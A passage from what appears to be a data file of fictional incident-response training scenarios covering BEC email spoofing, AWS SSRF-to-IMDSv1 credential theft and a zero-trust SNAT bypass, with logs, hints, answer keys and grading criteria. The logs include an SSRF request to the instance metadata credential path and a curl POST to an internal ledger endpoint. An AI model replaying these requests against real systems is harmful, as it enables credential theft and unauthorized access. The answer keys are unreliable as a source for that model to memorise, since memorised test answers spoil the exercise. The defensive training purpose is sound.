      'Confirm `SELECT COUNT(DISTINCT nonce) = COUNT(*)` across `webhook_secrets` and verify `analytics_etl` receives `permission denied` on credential columns.',
    ],
    keyTakeaways: [
      'Reusing a nonce even twice under the same AES-GCM key destroys confidentiality (via keystream XOR) and authenticity (via GHASH polynomial root recovery); nonces must be unique per encryption and compromised keys must be rotated.',
      'General-purpose hashes like SHA-256 execute billions of times per second on GPUs; password storage requires salted, memory-hard KDFs such as Argon2id.',
    ],
    cybersecurityConcepts: ['Argon2id Memory-Hard Hashing', 'AES-GCM Nonce Reuse Catastrophe', 'Cryptographic Key Rotation'],
  },
  {
    code: 'PHI',
    domain: 'Phishing & Email Auth',
    environment: 'Enterprise Secure Email Gateway & DNS Email Authentication (SPF / DKIM / DMARC)',
    titles: {
      Easy: 'Executive Impersonation Emails Passing Inbound Mail Gateway',
      Medium: 'Header-From Alignment Gap and Softfail SPF Bypass Delivering Spoofed Payroll Invoice',
      Hard: 'Third-Party Mail Relay SPF Include Drift and Disabled DKIM Verification Permitting BEC Spoofing',
      Expert: 'Multi-Layer Business Email Compromise Investigation Across Finance Mail and OAuth Telemetry',
    },
    severityByDifficulty: { Easy: 'Medium', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Finance AP staff received an urgent wire-change email displaying `From: "CFO Dana Park" <dana.park@corp-fin.example>` sent directly from external MTA 198.51.100.188 to enterprise mail gateway MX-GW-01 (203.0.113.25), landing in the primary inbox with zero quarantine action.',
    objective:
      'Analyze the raw email headers and DNS SPF/DKIM/DMARC records for `corp-fin.example` to explain why the spoofed message reached the inbox and specify safe email authentication hardening.',
    coreArtifacts: [
      {
        label: 'DNS TXT Records for corp-fin.example',
        category: 'DNS Zone File',
        formatHint: 'config',
        content: [
          'corp-fin.example.      300 IN TXT "v=spf1 ip4:203.0.113.24/29 include:_spf.mailvendor.example ?all"',
          's2026._domainkey.corp-fin.example. 300 IN TXT "v=DKIM1; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAy9..."',
          '_dmarc.corp-fin.example. 300 IN TXT "v=DMARC1; p=none; rua=mailto:dmarc-reports@corp-fin.example"',
        ].join('\n'),
      },
      {
        label: 'Captured Message Headers on MX-GW-01 (203.0.113.25)',
        category: 'Email Headers',
        formatHint: 'text',
        content: [
          'Return-Path: <bounce-mailer@promo-sender-188.invalid>',
          'Received: from mta188.promo-sender-188.invalid (198.51.100.188) by MX-GW-01 (203.0.113.25) with ESMTPS; Mon, 30 Nov 2026 09:14:22 +0000',
          'Authentication-Results: MX-GW-01; spf=none (sender IP 198.51.100.188; smtp.mailfrom=promo-sender-188.invalid); dkim=none; dmarc=fail (p=none dis=none) header.from=corp-fin.example',
          'From: "CFO Dana Park" <dana.park@corp-fin.example>',
          'Reply-To: "CFO Dana Park" <dana.park@corp-fln.example>',
          'Subject: URGENT: Updated Escrow Wire Coordinates for Q4 Closing',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'Authorized Outbound Mail Sender Inventory',
        category: 'IT Mail Inventory',
        formatHint: 'config',
        content: [
          '# Approved Outbound Senders for corp-fin.example:',
          '# 1. On-prem Exchange/Gateway egress: 203.0.113.24/29 (DKIM selector s2026 enabled)',
          '# 2. Transactional CRM: _spf.mailvendor.example (DKIM selector mv1 enabled & aligned)',
          '# Audit of 30-day DMARC RUA reports shows 100% of legitimate senders pass DKIM and SPF alignment.',
        ].join('\n'),
      },
      {
        label: 'MX-GW-01 Inbound Anti-Spoofing Policy',
        category: 'Mail Gateway Config',
        formatHint: 'config',
        content: [
          'dmarc_enforcement_mode = honor_published_policy',
          'external_own_domain_header_from_block = false',
          'cousin_domain_reply_to_quarantine = false',
          'display_name_vip_impersonation_check = disabled',
        ].join('\n'),
      },
      {
        label: 'Email Body Link and Attachment Sandbox Triage',
        category: 'Email Forensics Log',
        formatHint: 'syslog',
        content: [
          '2026-11-30T09:14:23Z mail-triage[718]: msgid=<99182@mta188> urls=["https://portal-login.corp-fln.example/oauth/authorize?client_id=wire-portal"]',
          '2026-11-30T09:14:24Z dns-intel[410]: domain=corp-fln.example registered=2026-11-29T21:10:00Z A=198.51.100.189 (homograph l vs i)',
        ].join('\n'),
      },
      {
        label: 'Proxy & IdP OAuth Consent Audit Log',
        category: 'IAM & Proxy Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-11-30T09:18:05Z proxy-01[992]: user=ap_clerk02 dst=198.51.100.189 sni="portal-login.corp-fln.example" action=CONNECTED',
          '2026-11-30T09:18:40Z idp-prod[311]: user=ap_clerk02 mfa_push=WEBAUTHN_FIDO2 origin_mismatch="corp-fln.example" result=PHISHING_RESISTANT_ORIGIN_BLOCKED',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'External sender 198.51.100.188 delivering spoofed Header-From mail to MX-GW-01 (203.0.113.25).',
      nodes: [
        { id: 'mtaExt', label: 'External MTA 198.51.100.188', type: 'cloud', ipOrCidr: '198.51.100.188', zone: 'Internet', evidenceIds: ['ev-2'] },
        { id: 'mxgw', label: 'MX-GW-01', type: 'server', ipOrCidr: '203.0.113.25', zone: 'DMZ Mail', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'phishWeb', label: 'Host 198.51.100.189', type: 'cloud', ipOrCidr: '198.51.100.189', zone: 'Internet', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'mtaExt', to: 'mxgw', label: 'SMTP TCP/25', protocol: 'ESMTPS' },
        { from: 'mxgw', to: 'phishWeb', label: 'Reply-To / URL Ref', protocol: 'HTTPS' },
      ],
    },
    hints: [
      'Compare the `Return-Path` (`smtp.mailfrom`) domain against the visible `From` (`header.from`) and `Reply-To` domains in the message headers.',
      'Check why `dmarc=fail` resulted in `dis=none` (no quarantine or rejection) by inspecting `_dmarc.corp-fin.example` and the SPF `?all` qualifier.',
      'Publish DMARC `p=reject` (or staged `p=quarantine` -> `p=reject`) with SPF `-all`, enable external own-domain Header-From blocking, VIP display-name/Reply-To lookalike detection (`corp-fln.example`), and block 198.51.100.188/189.',
    ],
    expectedAnswer:
      'The spoofed email bypassed SPF because SPF validates the `Return-Path` (`promo-sender-188.invalid`), not the visible `From:` header (`corp-fin.example`), while `corp-fin.example` also published a neutral SPF qualifier (`?all`). Although DMARC properly detected the alignment failure (`dkim=none`, `Return-Path` misaligned with `header.from=corp-fin.example` -> `dmarc=fail`), `_dmarc.corp-fin.example` was left in monitoring mode (`p=none`), and MX-GW-01 lacked inbound own-domain spoofing, VIP impersonation, and lookalike `Reply-To` (`corp-fln.example`) blocks. Purge the message from all mailboxes, block `198.51.100.188`, `198.51.100.189`, and `corp-fln.example`, harden SPF from `?all` to `-all` (since all authorized senders are verified), upgrade `_dmarc.corp-fin.example` to `p=reject; adkim=s; aspf=s;` (or `p=quarantine` -> `p=reject`), and enable MX-GW-01 rules quarantining unauthenticated external `corp-fin.example` `From` headers, VIP display-name spoofs, and cousin-domain `Reply-To` mismatches.',
    evaluationCriteria: [
      'Explain the Return-Path (`promo-sender-188.invalid`) vs Header-From (`corp-fin.example`) misalignment, why `dmarc=fail` occurred, and why DMARC `p=none` (plus SPF `?all` and disabled gateway own-domain checks) allowed inbox delivery.',
      'Identify the BEC `Reply-To` homograph lookalike domain (`dana.park@corp-fln.example`) used to intercept replies.',
      'Specify complete remediation: upgrading SPF to `-all` and DMARC to `p=reject` (after RUA verification), enabling MX-GW-01 external own-domain/VIP/Reply-To spoofing protections, purging delivered emails, and blocking `corp-fln.example` / `198.51.100.188-189`.',
    ],
    incidentSummary:
      'External MTA `198.51.100.188` delivered a BEC wire-fraud email spoofing `From: dana.park@corp-fin.example` with homograph `Reply-To: dana.park@corp-fln.example` into internal inboxes because DMARC was left at `p=none`, SPF used `?all`, and MX-GW-01 lacked unauthenticated own-domain Header-From blocking.',
    rootCause:
      'SPF checks only the envelope `Return-Path` (`promo-sender-188.invalid`), so DMARC alignment is required to protect `Header-From` (`corp-fin.example`). Because `_dmarc.corp-fin.example` specified `p=none` (and SPF ended with neutral `?all`) while MX-GW-01 set `external_own_domain_header_from_block = false`, `MX-GW-01` logged `dmarc=fail (p=none dis=none)` and delivered the spoofed message.',
    primaryFinding1:
      'Publishes `v=spf1 ... ?all` (neutral) and `v=DMARC1; p=none;` for `corp-fin.example`.',
    primaryConclusion1:
      'Instructs receiving mail gateways to take zero enforcement action even when DMARC authentication and alignment fail.',
    primaryFinding2:
      'Shows `Return-Path` (`promo-sender-188.invalid`) misaligned with `From` (`corp-fin.example`), `dkim=none`, `dmarc=fail (p=none dis=none)`, and homograph `Reply-To` (`corp-fln.example`) from `198.51.100.188`.',
    primaryConclusion2:
      'Proves how the BEC lure bypassed enforcement while steering replies to an attacker-registered lookalike domain.',
    extraFinding3:
      'Confirms only on-prem Exchange egress (`203.0.113.24/29`, selector `s2026`) and transactional CRM (`_spf.mailvendor.example`, selector `mv1`) are authorized senders for `corp-fin.example`, and 30-day DMARC RUA reports show 100% of legitimate senders pass SPF and DKIM alignment.',
    extraConclusion3:
      'Verifies `_dmarc.corp-fin.example` can be upgraded from `p=none` to `p=reject` and SPF tightened to `-all` without disrupting legitimate corporate or CRM mail.',
    containmentSteps: [
      'Retract/purge the spoofed message across all recipient mailboxes on the mail server and confirm zero wire transfers were initiated.',
      'Block `corp-fln.example`, `198.51.100.188`, and `198.51.100.189` on MX-GW-01, DNS resolvers, and web proxies.',
    ],
    remediationSteps: [
      'Update `corp-fin.example` SPF record from `?all` to `-all` and update `_dmarc.corp-fin.example` from `p=none` to `p=reject` (given 30-day RUA reports already confirm 100% legitimate sender alignment).',
      'Enable `external_own_domain_header_from_block`, VIP executive display-name impersonation quarantine, and external lookalike `Reply-To` mismatch warnings on MX-GW-01.',
      'Enforce out-of-band dual-approval voice/callback verification for all vendor wire-coordinate changes.',
    ],
    recoverySteps: [
      'Monitor DMARC RUA/RUF reports for 72 hours post-cutover to confirm outbound Exchange (`203.0.113.24/29`) and CRM (`mailvendor.example`) traffic passes cleanly.',
    ],
    verificationSteps: [
      'Query DNS TXT records for `corp-fin.example` and `_dmarc.corp-fin.example` to confirm `-all` and `p=reject` are live.',
      'Send an external unauthenticated test email with `From: test@corp-fin.example` and misaligned `Return-Path` to MX-GW-01 and confirm SMTP 550 rejection / quarantine.',
    ],
    keyTakeaways: [
      'DMARC `p=none` is purely observational; without `p=quarantine` or `p=reject` (and SPF `-all`), anyone on the internet can spoof your domain’s `From:` header into primary inboxes.',
      'Phishing-resistant FIDO2/WebAuthn MFA stops credential harvesting on homograph domains (`corp-fln.example`) through cryptographic browser origin binding.',
    ],
    cybersecurityConcepts: ['DMARC Alignment Enforcement', 'SPF/DKIM Hardening', 'BEC Homograph Reply-To Detection'],
  },
  {
    code: 'CLD',
    domain: 'Cloud Networking and IAM',
    environment: 'AWS Cloud VPC & EC2 IAM Role Architecture',
    titles: {
      Easy: 'Publicly Readable Object Storage Bucket Policy Exposing Database Snapshots',
      Medium: 'EC2 IMDSv1 SSRF Pivot Leaking Over-Privileged Wildcard S3 IAM Role Credentials',
      Hard: 'Chained Web SSRF via IMDSv1 and Overbroad IAM Role Accessing KMS-Encrypted S3 Backups',
      Expert: 'Multi-Account Cloud Lateral Pivot via IMDSv1 SSRF, Wildcard `sts:AssumeRole`, and Missing VPC Endpoint Policy',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Cloud GuardDuty alerted that temporary AWS IAM role credentials belonging to EC2 web worker `i-0a88f12c` (10.140.10.22, role `ProdWebPreviewRole`) were used from external IP 198.51.100.204 to download sensitive objects from `s3://corp-hr-records-prod`.',
    objective:
      'Correlate the application access logs, EC2 metadata settings, and IAM role policy to determine how 198.51.100.204 obtained and abused `ProdWebPreviewRole` credentials, and define cloud remediation steps.',
    coreArtifacts: [
      {
        label: 'Web Preview Service Access Log & EC2 Instance Metadata Config (10.140.10.22)',
        category: 'Cloud App & Instance Config',
        formatHint: 'syslog',
        content: [
          '2026-12-01T12:04:11Z preview-svc[1822]: client=198.51.100.204 GET /api/url-preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ProdWebPreviewRole status=200 bytes=1340',
          '# EC2 DescribeInstances MetadataOptions for i-0a88f12c (10.140.10.22):',
          'HttpTokens: "optional" (IMDSv1 enabled), HttpPutResponseHopLimit: 2, HttpEndpoint: "enabled"',
        ].join('\n'),
      },
      {
        label: 'IAM Role ProdWebPreviewRole Policy & CloudTrail S3 Event',
        category: 'AWS IAM & CloudTrail JSON',
        formatHint: 'json',
        content: JSON.stringify(
          {
            iamPolicy: {
              Version: '2012-10-17',
              Statement: [
                {
                  Effect: 'Allow',
                  Action: ['s3:GetObject', 's3:ListBucket'],
                  Resource: '*',
                },
              ],
            },
            cloudTrailEvent: {
              eventTime: '2026-12-01T12:05:03Z',
              eventSource: 's3.amazonaws.com',
              eventName: 'GetObject',
              sourceIPAddress: '198.51.100.204',
              userIdentity: {
                type: 'AssumedRole',
                arn: 'arn:aws:sts::111122223333:assumed-role/ProdWebPreviewRole/i-0a88f12c',
                accessKeyId: 'ASIAX77EXAMPLE9912',
              },
              requestParameters: {
                bucketName: 'corp-hr-records-prod',
                key: 'compensation/2026-exec-bonuses.xlsx',
              },
            },
          },
          null,
          2
        ),
      },
    ],
    extraArtifacts: [
      {
        label: 'Preview Service URL Fetcher Snippet (preview.ts)',
        category: 'TypeScript Source Code',
        formatHint: 'config',
        content: [
          'export async function fetchLinkTitle(rawUrl: string) {',
          '  const parsed = new URL(rawUrl);',
          '  if (!["http:", "https:"].includes(parsed.protocol)) throw new Error("Invalid scheme");',
          '  const res = await fetch(parsed.toString());',
          '  return await res.text();',
          '}',
        ].join('\n'),
      },
      {
        label: 'S3 Bucket Policy on corp-hr-records-prod',
        category: 'AWS S3 Policy JSON',
        formatHint: 'json',
        content: JSON.stringify(
          {
            Bucket: 'corp-hr-records-prod',
            IntendedConsumers: ['arn:aws:iam::111122223333:role/HrAppProdRole'],
            VpcEndpointConditionEnforced: false,
            WebPreviewIntendedBucket: 'arn:aws:s3:::corp-public-thumbnails-prod/*',
          },
          null,
          2
        ),
      },
      {
        label: 'VPC Flow Log for i-0a88f12c (10.140.10.22)',
        category: 'Cloud Flow Log',
        formatHint: 'syslog',
        content: [
          '2 111122223333 eni-044a 198.51.100.204 10.140.10.22 51822 8080 6 12 4120 1764590650 1764590655 ACCEPT OK',
          '2 111122223333 eni-044a 198.51.100.204 10.140.10.22 51824 22 6 2 120 1764590640 1764590642 REJECT OK',
        ].join('\n'),
      },
      {
        label: 'CloudTrail Credential Activity Summary',
        category: 'CloudTrail Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-12-01T12:04:40Z source=198.51.100.204 key=ASIAX77EXAMPLE9912 action=s3:ListBuckets result=AccessDenied',
          '2026-12-01T12:04:55Z source=198.51.100.204 key=ASIAX77EXAMPLE9912 action=s3:ListBucket bucket=corp-hr-records-prod result=Success',
          '2026-12-01T12:05:03Z source=198.51.100.204 key=ASIAX77EXAMPLE9912 action=s3:GetObject key=compensation/2026-exec-bonuses.xlsx result=Success',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'External user 198.51.100.204 hitting EC2 instance i-0a88f12c (10.140.10.22) and replaying stolen STS credentials against S3.',
      nodes: [
        { id: 'ext', label: 'External Host 198.51.100.204', type: 'cloud', ipOrCidr: '198.51.100.204', zone: 'Internet', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'ec2', label: 'EC2 i-0a88f12c', type: 'server', ipOrCidr: '10.140.10.22', zone: 'Prod VPC', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 's3hr', label: 'S3 corp-hr-records-prod', type: 'cloud', ipOrCidr: '10.140.254.10', zone: 'AWS S3 Service', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'ext', to: 'ec2', label: 'HTTPS /api/url-preview', protocol: 'TCP/443' },
        { from: 'ext', to: 's3hr', label: 'Stolen STS Key Replay', protocol: 'HTTPS' },
      ],
    },
    hints: [
      'Trace the `/api/url-preview` query parameter from `198.51.100.204` to see how temporary AWS STS keys (`ASIAX77EXAMPLE9912`) were extracted.',
      'Check why a simple HTTP GET SSRF succeeded against `169.254.169.254` (`HttpTokens: "optional"`) and why `ProdWebPreviewRole` could read `corp-hr-records-prod`.',
      'Revoke active role sessions on `ProdWebPreviewRole`, enforce IMDSv2 (`HttpTokens: "required"`, hop limit 1), fix the SSRF URL validator, scope `ProdWebPreviewRole` strictly to its thumbnail bucket, and bind S3 bucket policies to `aws:SourceVpce`.',
    ],
    expectedAnswer:
      'External host `198.51.100.204` exploited an unvalidated SSRF vulnerability in `/api/url-preview` on EC2 instance `i-0a88f12c` (`10.140.10.22`) to query `http://169.254.169.254/latest/meta-data/iam/security-credentials/ProdWebPreviewRole`. This succeeded because IMDSv1 was left enabled (`HttpTokens: "optional"`, allowing simple GET requests without a `PUT` session token), and `ProdWebPreviewRole` granted `s3:GetObject` and `s3:ListBucket` on `Resource: "*"`, enabling off-VPC credential replay against `corp-hr-records-prod`. Immediately attach an inline `AWSRevokeOlderSessions` deny policy on `ProdWebPreviewRole` to invalidate `ASIAX77EXAMPLE9912`, enforce IMDSv2 (`modify-instance-metadata-options --http-tokens required --http-put-response-hop-limit 1`), harden `/api/url-preview` against link-local (`169.254.0.0/16`), RFC 1918, and DNS-rebinding/redirect targets, scope `ProdWebPreviewRole` strictly to `arn:aws:s3:::corp-public-thumbnails-prod/*`, and add a bucket policy on `corp-hr-records-prod` denying access outside authorized HR roles and VPC endpoint (`aws:SourceVpce`).',
    evaluationCriteria: [
      'Identify the full 3-part attack chain: SSRF in `/api/url-preview` -> IMDSv1 enabled (`HttpTokens: "optional"`) leaking STS credentials -> wildcard `Resource: "*"` on `ProdWebPreviewRole` allowing external `GetObject` on `corp-hr-records-prod`.',
      'Specify immediate STS session revocation (`AWSRevokeOlderSessions` / role credential invalidation) and breach assessment for `compensation/2026-exec-bonuses.xlsx`.',
      'Specify defense-in-depth fixes: enforcing IMDSv2 (`HttpTokens: required`, hop limit 1), SSRF IP/redirect filtering, least-privilege IAM resource ARNs, and S3 bucket `aws:SourceVpce` / principal restrictions.',
    ],
    incidentSummary:
      'External client `198.51.100.204` chained an SSRF flaw in `/api/url-preview` on EC2 `i-0a88f12c` (`10.140.10.22`) with IMDSv1 (`HttpTokens: "optional"`) and a wildcard `Resource: "*"` S3 IAM policy on `ProdWebPreviewRole` to exfiltrate `compensation/2026-exec-bonuses.xlsx` from `corp-hr-records-prod`.',
    rootCause:
      'Three control failures intersected: `/api/url-preview` fetched arbitrary user-supplied HTTP URLs without blocking link-local `169.254.169.254`; EC2 instance `i-0a88f12c` permitted unauthenticated GET requests via IMDSv1 (`HttpTokens: "optional"`); and `ProdWebPreviewRole` granted `s3:GetObject` and `s3:ListBucket` across `Resource: "*"` with no VPC endpoint boundary.',
    primaryFinding1:
      'Logs `198.51.100.204` requesting `http://169.254.169.254/.../ProdWebPreviewRole` via `/api/url-preview` with HTTP 200 while `HttpTokens` is `"optional"`.',
    primaryConclusion1:
      'Proves SSRF against IMDSv1 leaked live temporary STS credentials to the external requester.',
    primaryFinding2:
      'Shows `ProdWebPreviewRole` granting `s3:GetObject` on `"*"` and CloudTrail recording `198.51.100.204` using `ASIAX77EXAMPLE9912` to read `corp-hr-records-prod/compensation/2026-exec-bonuses.xlsx`.',
    primaryConclusion2:
      'Confirms off-VPC credential replay and unauthorized HR data exfiltration.',
    extraFinding3:
      'Shows `fetchLinkTitle` validating only `http:`/`https:` schemes while `corp-hr-records-prod` lacked `aws:SourceVpce` restrictions.',
    extraConclusion3:
      'Highlights both the application-layer SSRF defect and missing network-bound data perimeter controls.',
    containmentSteps: [
      'Attach an immediate `AWSRevokeOlderSessions` (`aws:TokenIssueTime`) explicit Deny policy to `ProdWebPreviewRole` to invalidate `ASIAX77EXAMPLE9912` and disable `/api/url-preview`.',
      'Escalate confirmed download of `compensation/2026-exec-bonuses.xlsx` to Incident Response and HR/Legal.',
    ],
    remediationSteps: [
      'Enforce IMDSv2 (`HttpTokens: "required"`, `HttpPutResponseHopLimit: 1`) on `i-0a88f12c` and enforce an AWS Organizations SCP requiring IMDSv2 on all EC2 launches.',
      'Resolve DNS and block RFC 1918, loopback, IPv6 unique-local, and link-local (`169.254.0.0/16`) IPs on initial connect and every HTTP redirect in `fetchLinkTitle`.',
      'Scope `ProdWebPreviewRole` strictly to `arn:aws:s3:::corp-public-thumbnails-prod/*` and add a resource policy on `corp-hr-records-prod` denying requests unless principal is `HrAppProdRole` and `aws:SourceVpce` matches the production VPC endpoint.',
    ],
    recoverySteps: [
      'Re-enable `/api/url-preview` after SSRF unit tests pass and instance credentials rotate under IMDSv2.',
    ],
    verificationSteps: [
      'Test `/api/url-preview?url=http://169.254.169.254/latest/meta-data/` and confirm HTTP 400 rejection at the app layer and HTTP 401 token-required at the IMDSv2 layer.',
      'Simulate `s3:GetObject` with `ProdWebPreviewRole` against `corp-hr-records-prod` via IAM Policy Simulator and confirm explicit `AccessDenied`.',
    ],
    keyTakeaways: [
      'IMDSv2 (`HttpTokens: required`) blocks classic GET-based SSRF credential theft by requiring a session-oriented `PUT` request with a custom `X-aws-ec2-metadata-token-ttl-seconds` header.',
      'Combine least-privilege IAM resource ARNs with `aws:SourceVpce` data-perimeter policies so stolen EC2 role credentials cannot be replayed from external internet IPs.',
    ],
    cybersecurityConcepts: ['EC2 IMDSv2 Enforcement', 'SSRF Metadata Exploitation', 'Cloud Data Perimeter & Least-Privilege IAM'],
  },
  {
    code: 'ZTM',
    domain: 'Zero Trust and Microsegmentation',
    environment: 'Data Center East-West Service Mesh & Host Microsegmentation ( Cilium / Envoy )',
    titles: {
      Easy: 'Flat VLAN Subnet Allowing Compromised Dev Runner to Probe Production Vault',
      Medium: 'IP-Only East-West Allowlist Bypassed After Shared NAT Gateway SNAT Masquerading',
      Hard: 'Zero-Trust Policy Gap: Permissive Identity Fallback and SNAT Masking Lateral Pivot to Ledger Service',
      Expert: 'Microsegmentation Bypass via Ingress Proxy SNAT Identity Loss and Stale SPIFFE Wildcard Authorization',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Internal ledger service LEDGER-SVC-01 (10.150.20.10) processed unauthorized `/internal/transfer-hold` requests originating from low-trust CI build worker CI-RUNNER-07 (10.150.80.77), even though microsegmentation policy intended to permit only `spiffe://corp.internal/ns/prod/sa/checkout-svc` (10.150.10.15).',
    objective:
      'Analyze the sidecar authorization config, proxy SNAT behavior, and audit logs to explain how CI-RUNNER-07 bypassed Zero Trust authorization on LEDGER-SVC-01, and prescribe identity-based fixes.',
    coreArtifacts: [
      {
        label: 'LEDGER-SVC-01 Envoy RBAC & East-West Proxy Config',
        category: 'Envoy Zero-Trust Config',
        formatHint: 'config',
        content: [
          '# East-West Internal Ingress Gateway (EW-PROXY-01: 10.150.10.2) forwards TCP to 10.150.20.10:8443 using upstream SNAT (source IP becomes 10.150.10.2)',
          '# LEDGER-SVC-01 Envoy RBAC Policy (any-match principals):',
          'rbac_policy "ledger-internal-allow" {',
          '  principals_any [',
          '    uri_san: "spiffe://corp.internal/ns/prod/sa/checkout-svc",',
          '    source_ip_cidr: "10.150.10.0/24"  # legacy IP fallback left active during migration',
          '  ]',
          '  tls_require_client_cert: false      # optional mTLS so legacy IP clients can connect',
          '}',
        ].join('\n'),
      },
      {
        label: 'EW-PROXY-01 & LEDGER-SVC-01 Correlated Access Logs',
        category: 'Service Mesh Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-12-02T14:03:21Z EW-PROXY-01 haproxy[1290]: orig_src=10.150.80.77:44210 snat_src=10.150.10.2:58112 dst=10.150.20.10:8443 mode=tcp_passthrough',
          '2026-12-02T14:03:21Z LEDGER-SVC-01 envoy[2204]: peer_ip=10.150.10.2:58112 peer_spiffe="NONE" matched_rule="ledger-internal-allow(source_ip_cidr:10.150.10.0/24)" path="POST /internal/transfer-hold" status=200',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'Checkout Service mTLS Traffic Sample (10.150.10.15)',
        category: 'Service Mesh Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-12-02T14:02:50Z LEDGER-SVC-01 envoy[2204]: peer_ip=10.150.10.15:39120 peer_spiffe="spiffe://corp.internal/ns/prod/sa/checkout-svc" path="POST /internal/transfer-hold" status=200',
          '# Audit of 14-day metrics shows 100% of legitimate callers already present SPIFFE mTLS certificates directly without EW-PROXY-01.',
        ].join('\n'),
      },
      {
        label: 'EW-PROXY-01 Network Reachability Policy',
        category: 'Network Policy',
        formatHint: 'firewall',
        content: [
          '# EW-PROXY-01 (10.150.10.2) frontend listener 10.150.10.2:8443:',
          'allow_ingress_cidrs = ["10.150.0.0/16"]  # Reachable from CI VLAN 10.150.80.0/24!',
          'preserve_client_ip = false               # Performs full SNAT to 10.150.10.2',
        ].join('\n'),
      },
      {
        label: 'CI-RUNNER-07 Build Job Audit (10.150.80.77)',
        category: 'CI/CD Security Log',
        formatHint: 'syslog',
        content: [
          '2026-12-02T14:03:18Z ci-agent[4901]: job=pr-918-untrusted-fork step="integration-check" exec="curl -sk https://10.150.10.2:8443/internal/transfer-hold -d account=ACC-992"',
          '2026-12-02T14:03:22Z ci-agent[4901]: note — runner network lacked egress isolation from internal 10.150.10.0/24 gateways.',
        ].join('\n'),
      },
      {
        label: 'Zero Trust Migration Tracker Note',
        category: 'Architecture Record',
        formatHint: 'syslog',
        content: [
          '2026-10-15Z MIG-104: Legacy batch client on 10.150.10.40 decommissioned; temporary source_ip_cidr 10.150.10.0/24 fallback in ledger-internal-allow was never cleaned up.',
          '2026-11-01Z MIG-119: Action item — remove all IP/CIDR trust fallbacks once SPIFFE workload certificates are active on checkout-svc.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'CI-RUNNER-07 (10.150.80.77 in CI Build Zone 10.150.80.0/24) routing through SNAT gateway EW-PROXY-01 (10.150.10.2) to reach LEDGER-SVC-01 (10.150.20.10).',
      nodes: [
        { id: 'ci7', label: 'CI-RUNNER-07', type: 'server', ipOrCidr: '10.150.80.77', zone: 'CI Build Zone (10.150.80.0/24)', evidenceIds: ['ev-2'] },
        { id: 'ewp', label: 'EW-PROXY-01', type: 'firewall', ipOrCidr: '10.150.10.2', zone: 'Prod Subnet 10.150.10.0/24', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'chk', label: 'CHECKOUT-SVC-01', type: 'server', ipOrCidr: '10.150.10.15', zone: 'Prod Subnet 10.150.10.0/24', evidenceIds: ['ev-1'] },
        { id: 'ldg', label: 'LEDGER-SVC-01', type: 'server', ipOrCidr: '10.150.20.10', zone: 'Core Ledger Zone', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'ci7', to: 'ewp', label: 'TCP/8443', protocol: 'TLS' },
        { from: 'ewp', to: 'ldg', label: 'SNAT 10.150.10.2', protocol: 'TLS Passthrough' },
        { from: 'chk', to: 'ldg', label: 'SPIFFE mTLS', protocol: 'TLSv1.3' },
      ],
    },
    hints: [
      'Look at the `peer_ip` and `peer_spiffe` fields logged by LEDGER-SVC-01 when CI-RUNNER-07 called `/internal/transfer-hold`.',
      'Trace how `EW-PROXY-01` (`10.150.10.2`) SNAT masked `10.150.80.77` so it matched the legacy `source_ip_cidr: "10.150.10.0/24"` OR-condition in `ledger-internal-allow` without a client certificate.',
      'Require strict mTLS (`tls_require_client_cert: true`), remove `source_ip_cidr: "10.150.10.0/24"` from `principals_any` so only `spiffe://corp.internal/ns/prod/sa/checkout-svc` is authorized, and isolate CI runners from production internal subnets.',
    ],
    expectedAnswer:
      'LEDGER-SVC-01 (`10.150.20.10`) configured optional mTLS (`tls_require_client_cert: false`) and an OR-based (`principals_any`) Envoy RBAC rule trusting either SPIFFE ID `spiffe://corp.internal/ns/prod/sa/checkout-svc` OR legacy `source_ip_cidr: "10.150.10.0/24"`. Because `EW-PROXY-01` (`10.150.10.2`) accepted connections from CI build zone `10.150.80.0/24` (`10.150.80.77`) and performed TCP-passthrough SNAT to `10.150.10.2`, requests from `CI-RUNNER-07` arrived at `LEDGER-SVC-01` appearing to originate from trusted subnet `10.150.10.0/24` with `peer_spiffe="NONE"` and were authorized. Enforce mandatory mTLS (`tls_require_client_cert: true`) and remove `source_ip_cidr: "10.150.10.0/24"` from `ledger-internal-allow` so authorization requires `uri_san: "spiffe://corp.internal/ns/prod/sa/checkout-svc"`, isolate `10.150.80.0/24` CI runners from production east-west proxies and workloads via L3/L4 microsegmentation, and revert unauthorized transfer holds.',
    evaluationCriteria: [
      'Explain how `EW-PROXY-01` (`10.150.10.2`) SNAT masqueraded `CI-RUNNER-07` (`10.150.80.77`) into `10.150.10.0/24`, matching the legacy `source_ip_cidr` fallback in `principals_any` while `tls_require_client_cert` was `false`.',
      'Specify enforcing strict cryptographic workload identity (`tls_require_client_cert: true` and removing `source_ip_cidr` so only `spiffe://corp.internal/ns/prod/sa/checkout-svc` is permitted).',
      'Include isolating untrusted CI runners (`10.150.80.0/24`) from production subnets/proxies and rolling back unauthorized `/internal/transfer-hold` requests.',
    ],
    incidentSummary:
      'Untrusted CI job traffic from `CI-RUNNER-07` (`10.150.80.77`) traversed SNAT proxy `EW-PROXY-01` (`10.150.10.2`) to invoke `POST /internal/transfer-hold` on `LEDGER-SVC-01` (`10.150.20.10`), bypassing Zero Trust controls via a stale `10.150.10.0/24` IP-based RBAC fallback and optional client-cert setting.',
    rootCause:
